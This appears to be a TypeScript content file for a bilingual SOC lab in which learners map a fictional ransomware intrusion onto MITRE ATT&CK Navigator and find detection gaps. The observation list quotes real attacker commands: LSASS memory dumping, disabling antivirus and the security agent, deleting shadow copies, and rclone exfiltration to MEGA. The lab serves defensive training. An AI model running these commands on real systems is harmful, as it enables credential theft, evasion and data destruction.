import type { Block, L10n } from '../types';

// Online version of P1-1-LAB_ATTACK_Navigator_Threat_Informed_Defense_20261125.01.
// Short version (about 40 min, first contact with Navigator), 2026-12-07. Scenario and observations from the handout. The answer key (P1-1-KEY) is not part of the app.
const b = (en: string, fr: string): L10n => ({ en, fr });

const obs: [string, string, string, string, string][] = [
  ['1', 'D1 02:14', 'vpn-gw01', 'Attacker sends a crafted HTTP request to the internet-facing SSL-VPN portal and gets a shell on the appliance (unpatched vulnerability).', 'L’attaquant envoie une requête HTTP forgée au portail SSL-VPN exposé sur internet et obtient un shell sur l’équipement (vulnérabilité non corrigée).'],
  ['2', 'D1 02:31', 'owa-web01', 'A file `errorPage.aspx` is written in the IIS web root of the Outlook Web Access server; it accepts commands in a POST parameter.', 'Un fichier `errorPage.aspx` est écrit à la racine web IIS du serveur Outlook Web Access ; il accepte des commandes dans un paramètre POST.'],
  ['3', 'D1 02:40', 'owa-web01', '`w3wp.exe` launches `powershell.exe -nop -w hidden -enc JABjAD0A...` (Base64-encoded command).', '`w3wp.exe` lance `powershell.exe -nop -w hidden -enc JABjAD0A...` (commande encodée en Base64).'],
  ['4', 'D1 02:44', 'owa-web01', 'Beacon to `hxxps://cdn-sync[.]live` every 60 s using normal HTTPS POST requests.', 'Beacon vers `hxxps://cdn-sync[.]live` toutes les 60 s avec des requêtes HTTPS POST ordinaires.'],
  ['5', 'D1 02:52', 'owa-web01', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`'],
  ['6', 'D1 03:05', 'owa-web01', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).'],
  ['7', 'D1 03:20', 'owa-web01', '`net group "Domain Admins" /domain` and `net user svc_backup /domain`', '`net group "Domain Admins" /domain` et `net user svc_backup /domain`'],
  ['8', 'D1 03:26', 'owa-web01', '`AdFind.exe -f objectcategory=computer > pcs.txt`, followed by a ping sweep of 10.1.0.0/16.', '`AdFind.exe -f objectcategory=computer > pcs.txt`, suivi d’un balayage ping de 10.1.0.0/16.'],
  ['9', 'D1 03:41', 'dc01', 'Interactive logon to the domain controller with the `svc_backup` account (a Domain Admin) from owa-web01.', 'Ouverture de session interactive sur le contrôleur de domaine avec le compte `svc_backup` (un Domain Admin) depuis owa-web01.'],
  ['10', 'D1 03:55', 'fs01', '`mstsc.exe` session from owa-web01 to the file server fs01 using `svc_backup`.', 'Session `mstsc.exe` depuis owa-web01 vers le serveur de fichiers fs01 avec `svc_backup`.'],
  ['11', 'D2 01:10', '35 servers', 'PsExec copies `gup.exe` to `\\\\<host>\\ADMIN$` and starts it as a service on 35 servers.', 'PsExec copie `gup.exe` vers `\\\\<host>\\ADMIN$` et le démarre comme service sur 35 serveurs.'],
  ['12', 'D2 01:22', '35 servers', '`Set-MpPreference -DisableRealtimeMonitoring $true`; `net stop wazuh-agent`', '`Set-MpPreference -DisableRealtimeMonitoring $true` ; `net stop wazuh-agent`'],
  ['13', 'D2 01:40', 'fs01', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 GB)', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 Go)'],
  ['14', 'D2 02:05', 'fs01', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (upload to MEGA cloud storage).', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (envoi vers le stockage cloud MEGA).'],
  ['15', 'D2 04:30', '35 servers', '`vssadmin delete shadows /all /quiet` and `bcdedit /set {default} recoveryenabled No`', '`vssadmin delete shadows /all /quiet` et `bcdedit /set {default} recoveryenabled No`'],
  ['16', 'D2 04:32', '35 servers', 'Files renamed `*.oasis` and ransom note `README_OASIS.txt` dropped; ESXi VMs encrypted.', 'Fichiers renommés en `*.oasis` et note de rançon `README_OASIS.txt` déposée ; VM ESXi chiffrées.'],
];

// The techniques offered in the drop-down lists (observation 1 is the worked example, T1190).
const T = (id: string, name: string, tactic: string, en: string, fr: string) => ({ id, label: b(`${id} ${name} (${tactic}): ${en}`, `${id} ${name} (${tactic}) : ${fr}`) });
const OPTIONS = [
  T('T1003.001', 'LSASS Memory', 'Credential Access', 'steals passwords from the memory of the Windows process that keeps them', 'vole les mots de passe dans la mémoire du processus Windows qui les garde'),
  T('T1018', 'Remote System Discovery', 'Discovery', 'lists the other computers of the network', 'liste les autres ordinateurs du réseau'),
  T('T1021.001', 'Remote Desktop Protocol', 'Lateral Movement', 'opens a remote desktop (RDP) session on another computer', 'ouvre une session bureau à distance (RDP) sur un autre ordinateur'),
  T('T1021.002', 'SMB/Windows Admin Shares', 'Lateral Movement', 'copies and runs a program on other computers through the hidden ADMIN$ share', 'copie et lance un programme sur d’autres ordinateurs via le partage caché ADMIN$'),
  T('T1053.005', 'Scheduled Task', 'Persistence', 'creates a Windows scheduled task so the malware restarts by itself', 'crée une tâche planifiée Windows pour que le malware redémarre tout seul'),
  T('T1059.001', 'PowerShell', 'Execution', 'runs hidden or encoded PowerShell commands', 'exécute des commandes PowerShell cachées ou encodées'),
  T('T1071.001', 'Web Protocols', 'Command and Control', 'talks to the attacker’s server through normal-looking web (HTTPS) traffic', 'communique avec le serveur de l’attaquant via un trafic web (HTTPS) d’apparence normale'),
  T('T1078.002', 'Domain Accounts', 'Privilege Escalation', 'logs in with a stolen domain account', 'se connecte avec un compte de domaine volé'),
  T('T1087.002', 'Domain Account', 'Discovery', 'lists the accounts and admin groups of the domain', 'liste les comptes et groupes d’administrateurs du domaine'),
  T('T1486', 'Data Encrypted for Impact', 'Impact', 'encrypts the files to demand a ransom', 'chiffre les fichiers pour exiger une rançon'),
  T('T1490', 'Inhibit System Recovery', 'Impact', 'deletes backups and restore points so the victim cannot recover', 'supprime les sauvegardes et points de restauration pour empêcher la récupération'),
  T('T1505.003', 'Web Shell', 'Persistence', 'hides a small web page on a server that obeys the attacker’s commands', 'cache une petite page web sur un serveur, qui obéit aux commandes de l’attaquant'),
  T('T1560.001', 'Archive via Utility', 'Collection', 'packs the stolen files into one compressed, password-protected archive', 'regroupe les fichiers volés dans une archive compressée protégée par mot de passe'),
  T('T1567.002', 'Exfiltration to Cloud Storage', 'Exfiltration', 'uploads the stolen data to an online storage service', 'envoie les données volées vers un service de stockage en ligne'),
  T('T1685', 'Disable or Modify Tools', 'Defense Impairment', 'switches off the antivirus or the security agent', 'désactive l’antivirus ou l’agent de sécurité'),
];

const HINTS: Record<string, L10n> = {
  '2': b("A new page on a web server that obeys commands: the attacker has planted a backdoor to come back whenever they want.", "Une nouvelle page sur un serveur web qui obéit à des commandes : l’attaquant a installé une porte dérobée pour revenir quand il veut."),
  '3': b("Look at the program that is started, and how its command is hidden.", "Regardez le programme lancé, et comment sa commande est cachée."),
  '4': b("The infected server calls the attacker’s server every minute, hidden in ordinary web traffic.", "Le serveur infecté appelle le serveur de l’attaquant chaque minute, caché dans un trafic web ordinaire."),
  '5': b("`schtasks` creates a task that starts the malware again at every logon, so the attacker stays.", "`schtasks` crée une tâche qui relance le malware à chaque connexion : l’attaquant reste."),
  '6': b("`lsass.exe` is the Windows process that keeps the passwords in memory. Dumping it means stealing them.", "`lsass.exe` est le processus Windows qui garde les mots de passe en mémoire. Le copier, c’est les voler."),
  '7': b("The attacker asks the domain who the administrators are: they are exploring accounts.", "L’attaquant demande au domaine qui sont les administrateurs : il explore les comptes."),
  '8': b("A list of all computers and a ping sweep: the attacker maps the machines of the network.", "Une liste de tous les ordinateurs et un balayage ping : l’attaquant cartographie les machines du réseau."),
  '9': b("No hacking here: the attacker simply logs in with a real account they stole.", "Pas de piratage ici : l’attaquant se connecte simplement avec un vrai compte volé."),
  '10': b("`mstsc.exe` is the Windows Remote Desktop client: the attacker moves to another server.", "`mstsc.exe` est le client Bureau à distance de Windows : l’attaquant passe sur un autre serveur."),
  '11': b("`ADMIN$` is a hidden admin share. The attacker uses it to spread to 35 servers at once.", "`ADMIN$` est un partage d’administration caché. L’attaquant s’en sert pour se propager sur 35 serveurs d’un coup."),
  '12': b("The attacker switches off the antivirus and the SOC agent before the final blow.", "L’attaquant éteint l’antivirus et l’agent du SOC avant le coup final."),
  '13': b("7-Zip with a password: the attacker packs the HR and Finance files before stealing them.", "7-Zip avec un mot de passe : l’attaquant regroupe les fichiers RH et Finance avant de les voler."),
  '14': b("MEGA is an online storage service: the data leaves the company.", "MEGA est un service de stockage en ligne : les données quittent l’entreprise."),
  '15': b("Shadow copies and recovery mode are how Windows restores files. The attacker removes them.", "Les clichés instantanés et le mode de récupération servent à Windows pour restaurer les fichiers. L’attaquant les supprime."),
  '16': b("Files renamed and a ransom note: this is the encryption itself.", "Fichiers renommés et note de rançon : c’est le chiffrement lui-même."),
};

export const p11Content: Block[] = [
  { type: 'h2', id: 'overview', text: b('What you will do (40 min)', 'Ce que vous allez faire (40 min)') },
  { type: 'p', text: b(
    'ATT&CK Navigator is a free MITRE tool that shows the ATT&CK matrix in your browser. You will read an attack report, mark each attacker action on the matrix, then compare it with what your SOC can detect. At the end, the matrix shows in red where the SOC was blind.',
    'ATT&CK Navigator est un outil gratuit de MITRE qui affiche la matrice ATT&CK dans votre navigateur. Vous lisez un rapport d’attaque, vous marquez chaque action de l’attaquant sur la matrice, puis vous la comparez avec ce que votre SOC sait détecter. À la fin, la matrice montre en rouge où le SOC était aveugle.') },
  { type: 'img', src: 'img/p1-1-loop.jpg', alt: b('Five steps in a loop: 1 Read CTI, 2 Map, 3 Compare, 4 Prioritise, 5 Improve, then repeat with every new CTI report, incident or red-team exercise.', 'Cinq étapes en boucle : 1 Lire la CTI, 2 Cartographier, 3 Comparer, 4 Prioriser, 5 Améliorer, puis recommencer à chaque nouveau rapport CTI, incident ou exercice red team.'), caption: b('Threat-informed defense: read, map, compare, prioritise, improve', 'Défense guidée par la menace : lire, cartographier, comparer, prioriser, améliorer') },
  { type: 'table', head: [b('Step', 'Étape'), b('What you do', 'Ce que vous faites'), b('Time', 'Durée')], rows: [
    ['1', b('Open Navigator and learn the basic clicks', 'Ouvrir Navigator et apprendre les clics de base'), '8 min'],
    ['2', b('Choose a technique for each attacker action', 'Choisir une technique pour chaque action de l’attaquant'), '10 min'],
    ['3', b('Mark these techniques in Navigator', 'Marquer ces techniques dans Navigator'), '7 min'],
    ['4', b('Compare with the SOC and find the blind spots', 'Comparer avec le SOC et trouver les angles morts'), '12 min'],
    ['5', b('Answer two short questions', 'Répondre à deux questions courtes'), '3 min'],
  ] },
  { type: 'callout', tone: 'tip', title: b('What you need', 'Ce qu’il vous faut'), text: b(
    'A browser (Chrome, Edge or Firefox) and the file `AAL_SOC_coverage_layer.json` from the files of this activity, at the top of the page. Work in teams of 2 or 3. No virtual machine and no account are needed.',
    'Un navigateur (Chrome, Edge ou Firefox) et le fichier `AAL_SOC_coverage_layer.json` dans les fichiers de cette activité, en haut de la page. Travaillez en équipes de 2 ou 3. Aucune machine virtuelle ni aucun compte n’est nécessaire.') },

  { type: 'h2', id: 'scenario', text: b('The story', 'L’histoire') },
  { type: 'p', text: b(
    'You are a SOC analyst at Atlas Agro Logistics (AAL), a fictional Moroccan logistics company. The national CERT shared report CTI-2026-117 about the ransomware group GRAY OASIS, which hit a company like yours through its SSL-VPN. AAL uses the same VPN. Your CISO asks: “If GRAY OASIS attacked us tomorrow, where would we see it, and where would we be blind?”',
    'Vous êtes analyste SOC chez Atlas Agro Logistics (AAL), une entreprise logistique marocaine fictive. Le CERT national a partagé le rapport CTI-2026-117 sur le groupe ransomware GRAY OASIS, qui a frappé une entreprise comme la vôtre via son SSL-VPN. AAL utilise le même VPN. Votre RSSI demande : « Si GRAY OASIS nous attaquait demain, où le verrions-nous, et où serions-nous aveugles ? »') },
  { type: 'p', text: b('The report lists 16 attacker actions over two nights: 27 hours from the first access to the encryption. You will read them in step 2.', 'Le rapport liste 16 actions de l’attaquant sur deux nuits : 27 heures entre le premier accès et le chiffrement. Vous les lirez à l’étape 2.') },
  { type: 'img', src: 'img/p1-1-timeline.jpg', alt: b('Timeline of the 16 observations over two nights, from the VPN exploit at D1 02:14 to encryption at D2 04:32.', 'Chronologie des 16 observations sur deux nuits, de l’exploitation du VPN à J1 02:14 au chiffrement à J2 04:32.'), caption: b('The attack, hour by hour (numbers = observations)', 'L’attaque, heure par heure (numéros = observations)') },
  { type: 'callout', tone: 'instructor', title: b('Fictional scenario', 'Scénario fictif'), text: b(
    'GRAY OASIS, AAL and CTI-2026-117 are invented for training. The behaviours come from public ransomware reports and match real ATT&CK techniques.',
    'GRAY OASIS, AAL et CTI-2026-117 sont inventés pour la formation. Les comportements viennent de rapports publics sur des ransomwares et correspondent à de vraies techniques ATT&CK.') },

  { type: 'h2', id: 'step-1', text: b('Step 1 · Open Navigator and learn the basic clicks (8 min)', 'Étape 1 · Ouvrir Navigator et apprendre les clics de base (8 min)') },
  { type: 'step', n: '1.1', title: b('Open Navigator', 'Ouvrir Navigator'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Open https://mitre-attack.github.io/attack-navigator/', 'Ouvrez https://mitre-attack.github.io/attack-navigator/'),
      b('Click **Create New Layer**, then **Enterprise**.', 'Cliquez sur **Create New Layer**, puis **Enterprise**.'),
      b('Look at the matrix: each **column** is a tactic (the attacker’s goal), each **cell** is a technique (how they reach it).', 'Regardez la matrice : chaque **colonne** est une tactique (le but de l’attaquant), chaque **case** une technique (comment il l’atteint).'),
    ] },
    { type: 'question', q: { id: 'p11s-a1', kind: 'short', prompt: b('How many columns (tactics) does the matrix have?', 'Combien de colonnes (tactiques) la matrice compte-t-elle ?') } },
  ] },
  { type: 'step', n: '1.2', title: b('Practise on one technique', 'S’entraîner sur une technique'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Click the magnifier icon (**search & multiselect**) in the toolbar at the top.', 'Cliquez sur l’icône loupe (**search & multiselect**) dans la barre d’outils en haut.'),
      b('Type `T1190`. On the line **Exploit Public-Facing Application**, click the **select** button. Close the search panel.', 'Tapez `T1190`. Sur la ligne **Exploit Public-Facing Application**, cliquez sur le bouton **select**. Fermez le panneau de recherche.'),
      b('The cell now has a blue outline: it is selected.', 'La case a maintenant un contour bleu : elle est sélectionnée.'),
      b('Click the **123** icon (scoring) in the toolbar, type `1` and press Enter. The cell gets a color.', 'Cliquez sur l’icône **123** (scoring) dans la barre, tapez `1` et appuyez sur Entrée. La case prend une couleur.'),
      b('Click **deselect** in the toolbar. The blue outline disappears, the color stays.', 'Cliquez sur **deselect** dans la barre. Le contour bleu disparaît, la couleur reste.'),
    ] },
    { type: 'callout', tone: 'checkpoint', title: b('You know the three clicks', 'Vous connaissez les trois clics'), text: b('**Search and select**, **score 1**, **deselect**. That is all you need for the rest of the lab.', '**Rechercher et sélectionner**, **noter 1**, **désélectionner**. C’est tout ce qu’il faut pour la suite du lab.') },
  ] },

  { type: 'h2', id: 'step-2', text: b('Step 2 · Choose a technique for each attacker action (10 min)', 'Étape 2 · Choisir une technique pour chaque action de l’attaquant (10 min)') },
  { type: 'p', text: b('Read each observation and ask: what is the attacker trying to do here? Use the hint under it if you are stuck. Then choose the technique in the list. Each technique is used once, and disappears from the other lists when you choose it. Observation 1 is done for you.', 'Lisez chaque observation et demandez-vous : qu’essaie de faire l’attaquant ici ? Aidez-vous de l’indice en dessous si vous bloquez. Puis choisissez la technique dans la liste. Chaque technique sert une seule fois et disparaît des autres listes quand vous la choisissez. L’observation 1 est faite pour vous.') },
  { type: 'question', q: { id: 'p11s-b1', kind: 'match', prompt: b('The 16 observations of report CTI-2026-117', 'Les 16 observations du rapport CTI-2026-117'),
    example: { n: obs[0][0], text: b(`**${obs[0][1]} · ${obs[0][2]}**: ${obs[0][3]}`, `**${obs[0][1].replace('D', 'J')} · ${obs[0][2]}** : ${obs[0][4]}`), answer: b('T1190 Exploit Public-Facing Application (Initial Access): the attacker uses a flaw in an internet-facing server to get in.', 'T1190 Exploit Public-Facing Application (Initial Access) : l’attaquant utilise une faille d’un serveur exposé sur internet pour entrer.') },
    items: obs.slice(1).map(([n, time, host, en, fr]) => ({ n, hint: HINTS[n], text: b(`**${time} · ${host}**: ${en}`, `**${time.replace('D', 'J')} · ${host === '35 servers' ? '35 serveurs' : host}** : ${fr}`) })),
    options: OPTIONS } },
  { type: 'callout', tone: 'tip', title: b('Not sure?', 'Un doute ?'), text: b('Look at what the action achieves, not at the tool’s name. For example, 7-Zip is just a tool: here it is used to pack the stolen files.', 'Regardez ce que l’action permet d’obtenir, pas le nom de l’outil. Par exemple, 7-Zip n’est qu’un outil : ici, il sert à regrouper les fichiers volés.') },

  { type: 'h2', id: 'step-3', text: b('Step 3 · Mark these techniques in Navigator (7 min)', 'Étape 3 · Marquer ces techniques dans Navigator (7 min)') },
  { type: 'list', ordered: true, items: [
    b('Open the search (magnifier). Type the first technique ID of your list and click **select**.', 'Ouvrez la recherche (loupe). Tapez le premier ID de technique de votre liste et cliquez sur **select**.'),
    b('Without closing the panel, type the next ID and click **select** again. Repeat for all your techniques: the selections add up.', 'Sans fermer le panneau, tapez l’ID suivant et cliquez de nouveau sur **select**. Répétez pour toutes vos techniques : les sélections s’additionnent.'),
    b('Close the search, click **123**, type `1` and press Enter: all selected cells get the color at once. Then click **deselect**.', 'Fermez la recherche, cliquez sur **123**, tapez `1` et appuyez sur Entrée : toutes les cases sélectionnées prennent la couleur d’un coup. Puis cliquez sur **deselect**.'),
    b('Check: **16 cells** are colored (T1190 from step 1 and your 15 choices). If a cell is missing, it may be a sub-technique: click the small grip on the right of its parent to unfold it.', 'Vérifiez : **16 cases** sont colorées (T1190 de l’étape 1 et vos 15 choix). S’il en manque une, c’est peut-être une sous-technique : cliquez sur la petite poignée à droite de sa technique parente pour la déplier.'),
    b('Save: click the download icon (**download layer as json**). Keep the file, named for example `TEAMx_attack_layer.json`.', 'Enregistrez : cliquez sur l’icône de téléchargement (**download layer as json**). Gardez le fichier, nommé par exemple `TEAMx_attack_layer.json`.'),
  ] },

  { type: 'h2', id: 'step-4', text: b('Step 4 · Compare with the SOC and find the blind spots (12 min)', 'Étape 4 · Comparer avec le SOC et trouver les angles morts (12 min)') },
  { type: 'p', text: b('AAL’s SOC gave each technique a score from 0 to 3 for how well it can detect it. You will open this second layer and let Navigator compare the two.', 'Le SOC d’AAL a donné à chaque technique un score de 0 à 3 selon sa capacité à la détecter. Vous allez ouvrir cette seconde couche et laisser Navigator comparer les deux.') },
  { type: 'table', head: [b('SOC score', 'Score du SOC'), b('Meaning', 'Signification')], rows: [
    ['0', b('Not even logged: the SOC is blind', 'Même pas journalisé : le SOC est aveugle')],
    ['1', b('Logged, but no detection rule', 'Journalisé, mais aucune règle de détection')],
    ['2', b('A rule exists, never tested', 'Une règle existe, jamais testée')],
    ['3', b('Rule tested: the SOC would alert', 'Règle testée : le SOC alerterait')],
  ] },
  { type: 'list', ordered: true, items: [
    b('Click the **+** tab, then **Open Existing Layer → Upload from local**, and choose `AAL_SOC_coverage_layer.json`. It opens in a second tab.', 'Cliquez sur l’onglet **+**, puis **Open Existing Layer → Upload from local**, et choisissez `AAL_SOC_coverage_layer.json`. Elle s’ouvre dans un second onglet.'),
    b('Click the **+** tab again, then **Create Layer from Other Layers**, domain **Enterprise**.', 'Cliquez de nouveau sur l’onglet **+**, puis **Create Layer from Other Layers**, domaine **Enterprise**.'),
    b('Navigator names your layers with letters: your attack layer is **a**, the SOC layer is **b**. Check the letters shown in the panel.', 'Navigator nomme vos couches avec des lettres : votre couche d’attaque est **a**, la couche du SOC est **b**. Vérifiez les lettres affichées dans le panneau.'),
    b('In **score expression**, copy the formula below, then click **Create Layer**.', 'Dans **score expression**, copiez la formule ci-dessous, puis cliquez sur **Create Layer**.'),
    b('In the new layer, open **layer controls → color setup**: set the low value to `0` in white and the high value to `3` in red.', 'Dans la nouvelle couche, ouvrez **layer controls → color setup** : mettez la valeur basse à `0` en blanc et la valeur haute à `3` en rouge.'),
  ] },
  { type: 'code', lang: 'text', title: 'Score expression', code: 'a * (3 - b)' },
  { type: 'img', src: 'img/p1-1-gap.jpg', alt: b('The attack layer (a) and the coverage layer (b) are combined with the expression a × (3 − b) into a gap layer scored 0 to 3.', 'La couche d’attaque (a) et la couche de couverture (b) sont combinées par l’expression a × (3 − b) en une couche des lacunes notée de 0 à 3.'), caption: b('How the formula works: used by the attacker (a = 1) and not seen by the SOC (b = 0) gives 1 × 3 = 3, dark red', 'Fonctionnement de la formule : utilisée par l’attaquant (a = 1) et non vue par le SOC (b = 0) donne 1 × 3 = 3, rouge foncé') },
  { type: 'question', q: { id: 'p11s-c1', kind: 'long', prompt: b('Which techniques are dark red (score 3)? Are they at the beginning, in the middle or at the end of the attack?', 'Quelles techniques sont rouge foncé (score 3) ? Sont-elles au début, au milieu ou à la fin de l’attaque ?') } },
  { type: 'question', q: { id: 'p11s-c2', kind: 'long', prompt: b('The SOC detects T1486 (the encryption) perfectly. Why is that of little comfort?', 'Le SOC détecte parfaitement T1486 (le chiffrement). Pourquoi est-ce peu rassurant ?') } },

  { type: 'h2', id: 'step-5', text: b('Step 5 · Answer two short questions (3 min)', 'Étape 5 · Répondre à deux questions courtes (3 min)') },
  { type: 'question', q: { id: 'p11s-d1', kind: 'long', prompt: b('Which blind spot would you fix first, and why?', 'Quel angle mort corrigeriez-vous en premier, et pourquoi ?') } },
  { type: 'question', q: { id: 'p11s-d2', kind: 'long', prompt: b('Answer the CISO in one sentence: would AAL see GRAY OASIS, and when?', 'Répondez au RSSI en une phrase : AAL verrait-elle GRAY OASIS, et quand ?') } },
  { type: 'question', q: { id: 'p11s-ev', kind: 'evidence', prompt: b('Hand in: your attack layer (.json) and a screenshot of your gap layer.', 'À rendre : votre couche d’attaque (.json) et une capture d’écran de votre couche des lacunes.') } },
  { type: 'callout', tone: 'checkpoint', title: b('Key idea to remember', 'Idée clé à retenir'), text: b('ATT&CK turns an attack report into a map. Laying your detection coverage on that map shows where to invest first: the early steps of the attack, when there is still time to stop it.', 'ATT&CK transforme un rapport d’attaque en carte. Superposer votre couverture de détection sur cette carte montre où investir en premier : les premières étapes de l’attaque, quand il est encore temps de l’arrêter.') },
  { type: 'h3', text: b('References', 'Références') },
  { type: 'list', items: [
    b('MITRE ATT&CK Enterprise v20: https://attack.mitre.org', 'MITRE ATT&CK Enterprise v20 : https://attack.mitre.org'),
    b('ATT&CK Navigator user guide: https://github.com/mitre-attack/attack-navigator', 'Guide d’utilisation d’ATT&CK Navigator : https://github.com/mitre-attack/attack-navigator'),
    b('MITRE Center for Threat-Informed Defense: https://ctid.mitre.org', 'MITRE Center for Threat-Informed Defense : https://ctid.mitre.org'),
    b('CISA, “Best Practices for MITRE ATT&CK Mapping” (2023)', 'CISA, « Best Practices for MITRE ATT&CK Mapping » (2023)'),
  ] },
];
